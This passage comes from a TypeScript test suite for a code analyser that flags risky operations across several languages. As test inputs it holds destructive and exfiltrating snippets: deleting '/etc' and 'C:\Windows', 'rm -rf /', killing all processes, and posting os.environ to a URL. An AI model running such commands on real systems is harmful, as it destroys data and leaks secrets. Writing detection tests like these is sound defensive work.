    ['match', "import shutil\nmatch a:\n  case 1:\n    p = '/etc'\n  case _:\n    p = '/tmp/x'\nshutil.rmtree(p)", ['fs_delete(/tmp/x|R)', 'fs_delete(/etc|R)']],
  ]);
  table('node', [
    ['if and else', "let p; if (a) { p = '/etc' } else { p = '/tmp/x' }\nrequire('fs').rmSync(p, { recursive: true })", ['fs_delete(/tmp/x|R)', 'fs_delete(/etc|R)']],
    ['switch', "let p; switch (a) { case 1: p = '/etc'; break; default: p = '/tmp/x' }\nrequire('fs').unlinkSync(p)", ['fs_delete(/tmp/x)', 'fs_delete(/etc)']],
  ]);
  table('php', [['elseif', "<?php if ($a) { $p = '/etc'; } elseif ($b) { $p = '/usr'; } else { $p = '/tmp/x'; } unlink($p);", ['fs_delete(/tmp/x)', 'fs_delete(/usr)', 'fs_delete(/etc)']]]);
  table('perl', [['statement modifier', "$p = '/etc'; $p = '/tmp/x' if $a; unlink($p);", ['fs_delete(/tmp/x)', 'fs_delete(/etc)']]]);
  table('ruby', [
    ['case', "case a\nwhen 1\n  p = '/etc'\nelse\n  p = '/tmp/x'\nend\nFile.delete(p)", ['fs_delete(/tmp/x)', 'fs_delete(/etc)']],
    ['begin and rescue', "begin\n  p = '/etc'\nrescue => e\n  p = '/tmp/x'\nend\nFile.delete(p)", ['fs_delete(/tmp/x)', 'fs_delete(/etc)']],
  ]);
  table('powershell', [['if and else', "if ($a) { $p = 'C:\\Windows' } else { $p = 'C:\\tmp' }\n[System.IO.File]::Delete($p)", ['fs_delete(C:\\tmp)', 'fs_delete(C:\\Windows)']]]);

  const arms = (n: number): string => 'import shutil\n' + Array.from({ length: n }, (_, i) => `${i ? 'elif' : 'if'} a == ${i}:\n  p = '/d${i}'\n`).join('') + 'shutil.rmtree(p)';
  it('follows eight values and calls more than that dynamic', () => {
    expect(read('python', arms(8))).toEqual([7, 6, 5, 4, 3, 2, 1, 0].map((i) => `fs_delete(/d${i}|R)`));
    const many = read('python', arms(12));
    expect(many).toHaveLength(9);
    expect(many[8]).toContain('|D');
  });
});

describe('analyzeCode filters and pids', () => {
  table('python', [
    ['keyword filter', "db.users.delete_many(filter={'a': 1})", []],
    ['empty keyword filter', 'db.users.delete_many(filter={})', ['sql(DELETE FROM users)']],
    ['no filter', 'db.users.delete_many()', ['sql(DELETE FROM users)']],
    ['unreadable filter', 'db.users.delete_many(filter=q)', ['sql(DELETE FROM users WHERE $q|D)']],
    ['update with an empty filter', "db.users.update_many(filter={}, update={'$set': {'a': 1}})", ['sql(UPDATE users SET x = 1)']],
    ['update with a filter', "db.users.update_many({'b': 1}, {'$set': {'a': 1}})", []],
    ['pid -1', 'import os\nos.kill(-1, 9)', ['shell(kill -9 -1)']],
    ['signal -1', 'import os\nos.kill(5, -1)', []],
    ['environment in a request body', 'import os, requests\nrequests.post(url, json=dict(os.environ))', ['net_send(|D)', 'fs_read(env:*)']],
    ['environment for a child process', "import os, subprocess\nsubprocess.run(['ls'], env=os.environ)", ['shell(ls)']],
  ]);
  table('node', [
    ['where', 'prisma.user.deleteMany({ where: { id: 1 } })', []],
    ['empty where', 'prisma.user.deleteMany({ where: {} })', ['sql(DELETE FROM user)']],
    ['unreadable where', 'prisma.user.deleteMany({ where: w })', ['sql(DELETE FROM user WHERE $w|D)']],
    ['update without where', 'prisma.user.updateMany({ data: { a: 1 } })', ['sql(UPDATE user SET x = 1)']],
    ['signal -1', 'process.kill(5, -1)', []],
  ]);
  table('ruby', [['the pid follows the signal', 'Process.kill(9, -1)', ['shell(kill -9 -1)']], ['signal -1', 'Process.kill(-1, 5)', []]]);
});

describe('analyzeCode caps', () => {
  const chain = (n: number): string => "s = 'rm '\n" + "s += 'a'\n".repeat(n) + 'import os\nos.system(s)';
  it('follows 200 links of a chain, then the value is dynamic', () => {
    expect(read('python', chain(200))).toEqual([`shell(rm ${'a'.repeat(200)})`]);
    expect(read('python', chain(201))[0]).toContain('|D');
    expect(read('python', chain(4500))[0]).toContain('|D');
  });
  it('reads whole lines of the first 64 KB and says that it stopped', () => {
    const src = "import os\nos.system('ls')\n" + '# filler line\n'.repeat(5000) + "os.system('id')";
    expect(read('python', src)).toEqual(['shell(ls)', 'opaque(|D)']);
    expect(read('python', 'x'.repeat(65536))).toEqual([]);
    expect(read('python', 'x'.repeat(65537))).toEqual(['opaque(|D)']);
  });
  it('says so when a source is too tangled to read', () => {
    expect(read('node', 'x('.repeat(30000))).toContain('opaque(|D)');
    expect(read('node', '`${'.repeat(3000))).toContain('opaque(|D)');
  });
});

describe('analyzeCode limits', () => {
  it('returns nothing for a language it does not own', () => {
    expect(analyzeCode('shell', 'rm -rf /')).toEqual([]);
    expect(analyzeCode('cobol', "os.system('x')")).toEqual([]);
    expect(analyzeCode('python', '')).toEqual([]);
  });

  it('never throws on broken source', () => {
    const bits = ['(', ')', '[', '{', '}', "'", '"', '`', '${', '#{', '<<A', '<<<X\n', '%w[', '\\', '/', '"""', 'f"{', 'eval(', 'a.', '::', '$', '@', '\n', 'def f(', 'for x in ', '=>', 'constructor', '__proto__', ','];
    let seed = 7;
    for (let n = 0; n < 1500; n += 1) {
      let s = '';
      for (let k = 0; k < 12; k += 1) {
        seed = (seed * 1103515245 + 12345) % 2147483648;
        s += bits[Math.floor(seed / 65536) % bits.length];
      }
      for (const l of ['python', 'node', 'ruby', 'perl', 'php', 'powershell']) expect(() => analyzeCode(l, s)).not.toThrow();
    }
  });

  it('stays fast on hostile input', () => {
    const start = performance.now();
    analyzeCode('python', 'a=a+a\n'.repeat(3000) + 'os.system(a)');
    analyzeCode('node', 'a('.repeat(5000));
    analyzeCode('node', '`${'.repeat(3000));
    analyzeCode('python', `base64.b64decode("${'A'.repeat(200000)}")`);
    expect(performance.now() - start).toBeLessThan(5000);
  });
});
